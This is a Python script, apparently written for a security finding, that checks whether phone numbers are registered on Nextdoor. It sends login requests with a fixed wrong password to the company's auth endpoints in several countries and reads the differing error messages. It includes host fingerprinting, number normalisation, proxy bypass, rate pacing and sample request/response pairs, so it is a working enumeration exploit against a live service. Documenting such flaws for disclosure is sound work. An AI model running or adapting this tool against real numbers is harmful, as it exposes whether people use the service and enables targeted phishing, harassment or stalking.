#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Nextdoor samwise /v2/token —— grant_type=phone_number 手机号存在性 oracle
覆盖 auth.nextdoor.com / auth.nextdoor.co.uk / auth.nextdoor.nl / auth.nextdoor.de
（四台同一后端索引；auth.nextdoor.es/.it/.dk 是静态跳转，不适用）

task#29 / finding_id 1370(COM) + 1405(EU 三台)

判据（全部 HTTP 400，只看 error_description）：
  "Either your phone number or password is incorrect."  -> 已注册（进入口令校验）
  "User was not found: User not found."                -> 未注册
  "Parameter phone_number error: zero value"           -> phone_number 缺失/空（定标）
其他（invalid_client / 403 / 429 / 5xx / HTML / HTTP=000） -> 通道异常，记 UNKNOWN，不作结论

前置：号码必须归一为 E.164 带前导 +（+1/+44/+31 均可）。
      丢掉 + 或写成本地格式会一律落阴性 => 假阴性。
副作用：无（不触发短信、不发邮件），仅一次口令校验。
"""
import sys
import time

import requests

# EU 三台与 .com 同一 samwise；任意一台都能判任意国家码
HOSTS = [
    "https://auth.nextdoor.co.uk",
    "https://auth.nextdoor.nl",
    "https://auth.nextdoor.de",
    "https://auth.nextdoor.com",
]
CLIENT = "NEXTDOOR-WEB"
WRONG_PASS = "WrongPass123"          # 固定错误口令，不作口令尝试

REGISTERED = "Either your phone number or password is incorrect."
NOT_FOUND = "User was not found"
PARAM_MISSING = "Parameter phone_number error"


def check_host(host: str) -> bool:
    """第 0 步：确认打到真 samwise（istio-envoy 404 19B），而不是 CloudFront 静态跳转。"""
    try:
        r = requests.get(host + "/", timeout=15, allow_redirects=False)
    except Exception as e:
        print(f"[HOST-DOWN] {host} {e.__class__.__name__}")
        return False
    ok = (r.status_code == 404 and "istio-envoy" in r.headers.get("server", "")
          and "404 page not found" in (r.text or ""))
    print(f"[HOST{'OK' if ok else '-'}] {host} http={r.status_code} "
          f"server={r.headers.get('server')} len={len(r.content)}")
    return ok


def normalize(num: str) -> str:
    """归一化为 E.164：保留前导 +，去掉其余非数字字符。"""
    s = num.strip()
    plus = s.startswith("+")
    d = "".join(c for c in s if c.isdigit())
    return ("+" if plus else "") + d


def probe(sess: requests.Session, host: str, phone: str) -> tuple:
    data = {
        "grant_type": "phone_number",
        "phone_number": phone,
        "password": WRONG_PASS,
        "client_id": CLIENT,
        "scope": "openid email",
    }
    try:
        r = sess.post(host + "/v2/token", data=data, timeout=25)
    except Exception as e:
        return f"UNKNOWN(net:{e.__class__.__name__})", 0, ""

    body = r.text or ""
    if r.status_code == 400:
        if REGISTERED in body:
            return "REGISTERED", r.status_code, body
        if NOT_FOUND in body:
            return "NOT_REGISTERED", r.status_code, body
        if PARAM_MISSING in body:
            return "PARAM_MISSING", r.status_code, body
    if r.status_code == 429:
        return "RATE_LIMITED", r.status_code, body
    return f"UNKNOWN(http={r.status_code})", r.status_code, body


def main():
    if len(sys.argv) < 2:
        print("usage: python nextdoor_phone_grant_oracle.py [+E164 ...] [--host https://auth.nextdoor.nl]")
        print("例：python nextdoor_phone_grant_oracle.py +447700900123 +31633272893")
        print("定标建议：第一发用格式合法但未分配的号（UK 戏剧保留段 +447700900123）做阴性基线")
        sys.exit(1)

    args = sys.argv[1:]
    hosts = list(HOSTS)
    if "--host" in args:
        i = args.index("--host")
        hosts = [args[i + 1]]
        del args[i:i + 2]

    s = requests.Session()
    s.trust_env = False          # 本机有 TUN/fake-IP/全局代理时避免被环境变量改写
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "Accept": "*/*",
    })

    live = [h for h in hosts if check_host(h)]
    if not live:
        print("没有可用 samwise 主机（注意 es/it/dk 是 CloudFront 静态跳转，不是认证服务）")
        sys.exit(2)

    host = live[0]
    print(f"--- 使用 {host}（EU/COM 同一后端索引） ---")

    # 空参定标
    verdict, code, body = probe(s, host, "")
    print(f"[CALIB zero-value ] http={code} {body[:120]!r}")

    for i, raw in enumerate(args):
        phone = normalize(raw)
        if i:
            time.sleep(2.0)      # 串行、每号只发一次
        verdict, code, body = probe(s, host, phone)
        print(f"[{verdict:16s}] {phone:16s} http={code} {body[:160]!r}")

    print("\n判据：REGISTERED=已注册 / NOT_REGISTERED=未注册 / "
          "RATE_LIMITED、UNKNOWN、http=0 一律记为待测，不要当阴性")


if __name__ == "__main__":
    main()


# ---------------------------------------------------------------------------
# 原始请求（判据以这条为准）
#
# POST /v2/token HTTP/1.1
# Host: auth.nextdoor.co.uk            （.nl / .de / .com 同行为）
# Content-Type: application/x-www-form-urlencoded
#
# grant_type=phone_number&phone_number=%2B447700900123&password=WrongPass123&client_id=NEXTDOOR-WEB&scope=openid%20email
#
# 阳性: HTTP/1.1 400 {"error":"invalid_grant","error_description":"Either your phone number or password is incorrect."}   len=176
# 阴性: HTTP/1.1 400 {"error":"invalid_grant","error_description":"User was not found: User not found."}                 len=158
# 缺参: HTTP/1.1 400 {"error":"invalid_grant","error_description":"Parameter phone_number error: zero value"}
# 非 oracle 主机: CloudFront 403 "This distribution is not configured to allow the HTTP request method that was used"
#
# 主机定标：GET / -> HTTP 404 19B text/plain, Server: istio-envoy, body "404 page not found"
#           与 auth.nextdoor.com 逐字节同形 = 同一 samwise
#
# 注意：不要改成 grant_type=password&username=+44... —— 那是另一套索引，
#       返回 404 {"error":"not_found","error_description":"Email or phone number not found."}，
#       与本判据不通用。
# ---------------------------------------------------------------------------